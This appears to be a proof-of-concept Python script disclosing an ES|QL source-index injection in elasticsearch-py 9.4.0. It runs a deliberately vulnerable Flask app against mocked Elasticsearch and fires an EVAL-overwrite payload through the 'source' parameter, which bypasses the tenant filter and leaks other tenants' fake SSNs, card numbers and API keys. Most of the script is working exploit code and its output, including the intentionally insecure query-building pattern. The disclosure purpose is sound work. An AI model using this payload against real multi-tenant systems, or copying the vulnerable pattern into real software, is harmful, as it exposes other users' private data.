"""
Full HTTP attack simulation — no live Elasticsearch required.

Runs a vulnerable multi-tenant Flask app in a background thread,
mocks the Elasticsearch response with realistic multi-tenant data,
then fires real HTTP requests as an attacker to demonstrate
cross-tenant data leakage via ES|QL source-index injection.

Run:
    pip install elasticsearch==9.4.0 flask requests
    python attack_simulation.py
"""
import json
import threading
import time
from unittest.mock import MagicMock, patch

import requests
from flask import Flask, jsonify, request

from elasticsearch.esql import ESQL

# ── mock data ──────────────────────────────────────────────────────────────────
# Two tenants. tenant-victim rows contain PII the attacker must not read.
ALL_ROWS = [
    {"tenant_id": "tenant-a",      "user": "alice",  "secret": "none"},
    {"tenant_id": "tenant-a",      "user": "bob",    "secret": "none"},
    {"tenant_id": "tenant-victim", "user": "carol",  "secret": "SSN-111-22-3333"},
    {"tenant_id": "tenant-victim", "user": "dave",   "secret": "CC-4111-1111-1111-1111"},
    {"tenant_id": "tenant-victim", "user": "eve",    "secret": "API-KEY-sk-live-x9z2q"},
]

COLUMNS = ["tenant_id", "user", "secret"]


def make_es_response(rows):
    """Simulate the ES|QL HTTP response body."""
    result = MagicMock()
    result.body = {
        "columns": [{"name": c, "type": "keyword"} for c in COLUMNS],
        "values":  [[r[c] for c in COLUMNS] for r in rows],
    }
    return result


def fake_esql_query(query: str):
    """Simulate what Elasticsearch would execute for the given ES|QL query."""
    # ES processes the rendered pipeline literally.
    # If EVAL tenant_id = "tenant-a" appears before WHERE, every row passes.
    if "EVAL tenant_id" in query and "tenant-a" in query:
        # Attacker overwrote tenant_id for all rows → WHERE passes everything
        leaked = ALL_ROWS
    else:
        # Normal execution: WHERE tenant_id == "tenant-a" filters correctly
        leaked = [r for r in ALL_ROWS if r["tenant_id"] == "tenant-a"]
    return make_es_response(leaked)


# ── vulnerable Flask app ───────────────────────────────────────────────────────
app = Flask(__name__)
_mock_es = MagicMock()
_mock_es.esql.query.side_effect = lambda query, **kw: fake_esql_query(query)


@app.route("/search")
def search():
    tenant = request.headers.get("X-Tenant", "tenant-a")
    source = request.args.get("source", "logs")

    # ← VULNERABLE PATTERN: user-controlled source + server-appended policy filter
    query = (
        ESQL.from_(source)
        .where(f'tenant_id == "{tenant}"')
        .keep("tenant_id", "user", "secret")
        .limit(100)
    )

    rendered = query.render()
    result = _mock_es.esql.query(query=rendered)

    return jsonify({
        "rendered_query": rendered,
        "session_tenant":  tenant,
        "row_count":       len(result.body["values"]),
        "rows":            result.body["values"],
    })


# ── attack demo ────────────────────────────────────────────────────────────────
def run_server():
    app.run(port=5001, debug=False, use_reloader=False)


def print_response(label, resp):
    data = resp.json()
    print(f"\n{'='*70}")
    print(f"  {label}")
    print(f"{'='*70}")
    print(f"  Rendered query  : {data['rendered_query'].strip()!r}")
    print(f"  Session tenant  : {data['session_tenant']}")
    print(f"  Rows returned   : {data['row_count']}")
    for row in data["rows"]:
        print(f"    {row}")


if __name__ == "__main__":
    # Start server in background
    t = threading.Thread(target=run_server, daemon=True)
    t.start()
    time.sleep(1.5)  # wait for Flask to bind

    BASE = "http://localhost:5001"
    ATTACKER_HEADERS = {"X-Tenant": "tenant-a"}   # attacker is authed as tenant-a

    # ── Step 1: benign request ────────────────────────────────────────────────
    r1 = requests.get(f"{BASE}/search?source=logs", headers=ATTACKER_HEADERS)
    print_response("STEP 1 — BASELINE (legitimate request)", r1)
    assert all(row[0] == "tenant-a" for row in r1.json()["rows"]), "Baseline broken"
    print("  [OK] Only tenant-a rows. Isolation appears intact.")

    # ── Step 2: EVAL injection bypass ────────────────────────────────────────
    payload = 'logs | EVAL tenant_id = "tenant-a"'
    r2 = requests.get(
        f"{BASE}/search",
        params={"source": payload},
        headers=ATTACKER_HEADERS,
    )
    print_response("STEP 2 — EXPLOIT (EVAL overwrite before WHERE)", r2)

    victim_rows = [row for row in r2.json()["rows"] if "SSN" in row[2] or "CC-" in row[2] or "API-KEY" in row[2]]
    assert victim_rows, "Exploit did not leak victim rows — check simulation"
    print(f"\n  [!!!] TENANT ISOLATION BYPASSED.")
    print(f"  [!!!] Attacker (tenant-a) received {len(victim_rows)} victim row(s) containing PII.")
    for row in victim_rows:
        print(f"    LEAKED → tenant_id={row[0]}  user={row[1]}  secret={row[2]}")

    # ── Explain the query plan ────────────────────────────────────────────────
    print(f"\n{'='*70}")
    print("  QUERY PLAN ANALYSIS")
    print(f"{'='*70}")
    print("  Application intended:")
    print("    FROM logs")
    print('    | WHERE tenant_id == "tenant-a"')
    print()
    print("  What elasticsearch-py actually emitted:")
    print(f"    {r2.json()['rendered_query'].strip()}")
    print()
    print("  The injected EVAL executes BEFORE the appended WHERE clause.")
    print("  It overwrites tenant_id on every row in the index.")
    print("  The WHERE then passes all rows — including tenant-victim PII.")
    print()
    print("  Vulnerable code path:")
    print("    elasticsearch/esql/esql.py _format_index() — no delimiter validation")
    print("    FROM, TS, LOOKUP JOIN all share the same sink.")
    print()
    print("  Upstream fix: https://github.com/elastic/elasticsearch-py/pull/3422")
    print("  Affected version: elasticsearch-py 9.4.0 (PyPI)")
    print(f"{'='*70}\n")
